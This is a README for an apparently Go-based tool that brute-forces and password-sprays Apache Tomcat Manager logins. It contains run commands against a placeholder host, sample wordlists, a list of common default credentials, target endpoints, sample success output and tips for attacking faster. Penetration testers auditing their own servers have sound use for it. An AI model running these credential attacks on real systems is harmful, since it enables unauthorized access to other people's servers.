# Tomcat Manager Brute Force Tool

A concurrent brute force/password spray tool for Apache Tomcat Manager written in Go.

## Features

- **Concurrent attacks**: Configurable number of threads for faster testing
- **Flexible credential input**: Support for wordlists or single credentials
- **Password spraying**: Test one password across multiple users
- **Progress tracking**: Real-time feedback on attack progress
- **Stop on success**: Optionally stop after finding first valid credential
- **Verbose mode**: Show all attempts including failures
- **Customizable timeouts**: Configure HTTP request timeouts

## Installation

```bash
go build -o tomcat-brute main.go
```

## Usage

### Basic Usage

```bash
# Brute force with wordlists
./tomcat-brute -target http://target.com:8080 -userfile users.txt -passfile passwords.txt

# Single credential test
./tomcat-brute -target http://target.com:8080/manager/html -user admin -pass admin

# Password spray (one password, multiple users)
./tomcat-brute -target http://target.com:8080 -userfile users.txt -pass password123

# Username spray (one user, multiple passwords)
./tomcat-brute -target http://target.com:8080 -user admin -passfile passwords.txt
```

### Advanced Options

```bash
# Use 20 concurrent threads
./tomcat-brute -target http://target.com:8080 -userfile users.txt -passfile passwords.txt -threads 20

# Verbose mode (show all attempts)
./tomcat-brute -target http://target.com:8080 -userfile users.txt -passfile passwords.txt -verbose

# Stop on first valid credential
./tomcat-brute -target http://target.com:8080 -userfile users.txt -passfile passwords.txt -stop

# Custom timeout (30 seconds)
./tomcat-brute -target http://target.com:8080 -userfile users.txt -passfile passwords.txt -timeout 30
```

## Command Line Options

| Flag | Description | Default |
|------|-------------|---------|
| `-target` | Target URL (required) | - |
| `-userfile` | File containing usernames (one per line) | - |
| `-passfile` | File containing passwords (one per line) | - |
| `-user` | Single username to test | - |
| `-pass` | Single password to test | - |
| `-threads` | Number of concurrent threads | 10 |
| `-timeout` | HTTP timeout in seconds | 10 |
| `-verbose` | Show all attempts including failures | false |
| `-stop` | Stop on first valid credential | false |

## Example Wordlists

Create sample wordlists for testing:

**users.txt:**
```
admin
tomcat
manager
root
administrator
```

**passwords.txt:**
```
admin
password
tomcat
manager
s3cret
12345
```

## Common Default Credentials

Tomcat often comes with these default credentials:
- `admin:admin`
- `tomcat:tomcat`
- `admin:tomcat`
- `tomcat:admin`
- `admin:password`
- `manager:manager`
- `role1:role1`
- `both:tomcat`

## Output Example

```
[*] Tomcat Manager Brute Force Tool
[*] Target: http://target.com:8080/manager/html
[*] Threads: 10

[*] Loaded 5 username(s) and 10 password(s)
[*] Starting brute force attack...

[+] SUCCESS: admin:password123
[*] Attempts: 23

[*] Attack completed!
[*] Time elapsed: 5.234s
[*] Total attempts: 50

[+] Valid credentials found:
[+] admin:password123
```

## Rate Limiting

The tool includes a 100ms delay between requests to avoid overwhelming the target server. This can be adjusted in the code if needed for your specific use case.

## Common Tomcat Manager Endpoints

- `/manager/html` - HTML interface (default)
- `/manager/text` - Text interface
- `/manager/jmxproxy` - JMX proxy interface
- `/manager/status` - Status page

## Troubleshooting

### Connection Refused
- Ensure Tomcat is running
- Check the port number (default is 8080)
- Verify firewall rules

### 403 Forbidden
- The manager app might be restricted by IP
- Check `manager/META-INF/context.xml` for IP restrictions

### Slow Performance
- Increase threads: `-threads 20`
- Decrease timeout: `-timeout 5`
- Use smaller wordlists

## License

This tool is provided for educational and authorized security testing purposes only.

